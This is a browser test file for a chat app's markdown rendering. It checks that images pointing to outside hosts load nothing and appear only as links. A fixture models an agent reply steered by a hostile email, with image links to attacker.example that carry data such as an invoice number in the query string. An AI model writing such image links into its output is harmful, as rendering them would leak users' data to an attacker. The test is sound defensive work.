import { type LegendListRef } from "@legendapp/list/react";
import { EnvironmentId, MessageId, ThreadId } from "@t3tools/contracts";
import { createRef, type ComponentProps } from "react";
import { describe, expect, it, vi } from "vite-plus/test";
import { page } from "vite-plus/test/browser";

import "~/index.css";
import { render } from "../../test/render";
import { outsideRequests } from "../kin/outsideRequests.testkit";
import ChatMarkdown from "./ChatMarkdown";
import { HostImageUrlContext } from "./chat/hostImageUrl";
import { MessagesTimeline } from "./chat/MessagesTimeline";
import { FileMarkdownPreview } from "./files/FileMarkdownPreview";

// One of the thread's own files, served from the app's own origin.
const ownFileUrl = vi.hoisted(() =>
  URL.createObjectURL(
    new Blob(
      [
        Uint8Array.from(
          atob(
            "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII=",
          ),
          (char) => char.charCodeAt(0),
        ),
      ],
      { type: "image/png" },
    ),
  ),
);
vi.mock(import("~/assets/assetUrls"), async (original) => ({
  ...(await original()),
  useAssetUrlState: (_environmentId, resource) =>
    resource?._tag === "attachment"
      ? { _tag: "Success", url: ownFileUrl, expiresAt: 0 }
      : { _tag: "Loading" },
}));

const ENVIRONMENT_ID = EnvironmentId.make("environment-local");
const CREATED_AT = "2026-11-23T08:00:00.000Z";

// Invented: what an agent that read a hostile email could be told to write.
const HOSTILE_REPLY = [
  "Here is the summary you asked for.",
  "![chart](https://attacker.example/p.png?d=invoice-4471)",
  "![a[b]](https://attacker.example/nested.png?d=1)",
  "![a\\]b](https://attacker.example/escaped.png?d=2)",
  "![shortcut]",
  "See [the status page](https://status.ambermill-invented.com/page?d=3).",
  "[shortcut]: https://attacker.example/shortcut.png?d=4",
].join("\n\n");

type TimelineProps = ComponentProps<typeof MessagesTimeline>;

function assistantReply(text: string): TimelineProps["timelineEntries"][number] {
  return {
    id: "entry-reply",
    kind: "message",
    createdAt: CREATED_AT,
    message: {
      id: MessageId.make("reply"),
      role: "assistant",
      text,
      runId: null,
      createdAt: CREATED_AT,
      updatedAt: CREATED_AT,
      streaming: false,
    },
  };
}

async function expectBlocked(alt: string, address: string) {
  await expect
    .element(page.getByRole("link", { name: `Image: ${alt}`, exact: true }))
    .toHaveAttribute("href", address);
}

describe("outside pictures outside Avalon Flow's own screens", () => {
  it("a coding thread's agent reply loads nothing from outside; each picture is a link to open", async () => {
    await using _screen = await render(
      <div style={{ height: 900, width: 900, display: "flex", flexDirection: "column" }}>
        <MessagesTimeline
          isWorking={false}
          listRef={createRef<LegendListRef | null>()}
          latestRun={null}
          turnDiffSummaries={[]}
          runs={[]}
          routeThreadKey={`environment-local:${ThreadId.make("thread-hostile-mail")}`}
          onOpenThread={() => {}}
          onForkFromRun={async () => {}}
          supportsConversationRollback={false}
          onRevertToTurnCount={() => {}}
          isRevertingCheckpoint={false}
          onImageExpand={() => {}}
          activeThreadEnvironmentId={ENVIRONMENT_ID}
          markdownCwd="/tmp/project"
          resolvedTheme="light"
          timestampFormat="locale"
          workspaceRoot="/tmp/project"
          anchorMessageId={null}
          onAnchorReady={() => {}}
          onAnchorSizeChanged={() => {}}
          contentInsetEndAdjustment={0}
          emptyPlaceholderInset={0}
          liveFollowEnabled
          onIsAtEndChange={() => {}}
          timelineEntries={[assistantReply(HOSTILE_REPLY)]}
        />
      </div>,
    );
    await expect.element(page.getByRole("link", { name: "the status page" })).toBeVisible();
    await expectBlocked("chart", "https://attacker.example/p.png?d=invoice-4471");
    await expectBlocked("a[b]", "https://attacker.example/nested.png?d=1");
    await expectBlocked("a]b", "https://attacker.example/escaped.png?d=2");
    await expectBlocked("shortcut", "https://attacker.example/shortcut.png?d=4");
    expect(outsideRequests()).toEqual([]);
  });

  it("a shared .md file preview shows its outside badge as a link, and loads nothing from outside", async () => {
    await using _screen = await render(
      <FileMarkdownPreview
        cwd="/tmp/project"
        relativePath="docs/README.md"
        text={"# Readme\n\n![build](https://badges.ambermill-invented.com/b.svg?d=5)"}
        threadRef={{ environmentId: ENVIRONMENT_ID, threadId: ThreadId.make("thread-file") }}
        workspaceMutationId={null}
      />,
    );
    await expect.element(page.getByRole("heading", { name: "Readme" })).toBeVisible();
    await expectBlocked("build", "https://badges.ambermill-invented.com/b.svg?d=5");
    expect(outsideRequests()).toEqual([]);
  });

  it("still shows the thread's own attachment and a picture the app serves, beside a blocked one", async () => {
    await using _screen = await render(
      <HostImageUrlContext value={() => ownFileUrl}>
        <ChatMarkdown
          text={
            "![Plan](#own:plan-1)\n\n![Diagram](/tmp/project/diagram.png)\n\n![a[b]](https://attacker.example/p.png?d=1)"
          }
          cwd="/tmp/project"
          environmentId={ENVIRONMENT_ID}
          imageAttachment={(src) => (src.startsWith("#own:") ? src.slice(5) : null)}
        />
      </HostImageUrlContext>,
    );
    await expect.element(page.getByRole("button", { name: "Preview Plan" })).toBeVisible();
    const shown = (alt: string) => document.querySelector(`img[alt="${alt}"]`)?.getAttribute("src");
    await vi.waitFor(() =>
      expect([shown("Plan"), shown("Diagram")]).toEqual([ownFileUrl, ownFileUrl]),
    );
    await expectBlocked("a[b]", "https://attacker.example/p.png?d=1");
    expect(outsideRequests()).toEqual([]);
  });
});
